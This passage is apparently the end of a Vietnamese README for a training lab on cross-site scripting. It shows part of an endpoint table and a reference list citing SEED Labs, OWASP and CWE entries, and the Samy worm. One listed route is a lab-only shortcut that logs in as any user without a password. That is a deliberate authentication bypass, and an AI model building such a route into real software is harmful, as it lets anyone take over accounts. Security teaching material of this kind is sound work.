| GET | `/lab/login/<user>` | Shortcut đăng nhập nhanh (chỉ lab) |
| GET | `/avatar/<user>.svg` | Avatar SVG |
| GET | `/healthz` | Health check |

## Phụ lục B — Tài liệu tham khảo

- SEED Labs — *Cross-Site Scripting Attack Lab (Elgg)*, Syracuse University.
- OWASP Top 10 2021 — A03:2021 Injection.
- MITRE CWE-79: Improper Neutralization of Input During Web Page Generation.
- MITRE CWE-352: Cross-Site Request Forgery (CSRF).
- OWASP Cross Site Scripting Prevention Cheat Sheet.
- Sự kiện Samy worm trên MySpace (2005) — bài học kinh điển về self-propagating XSS.
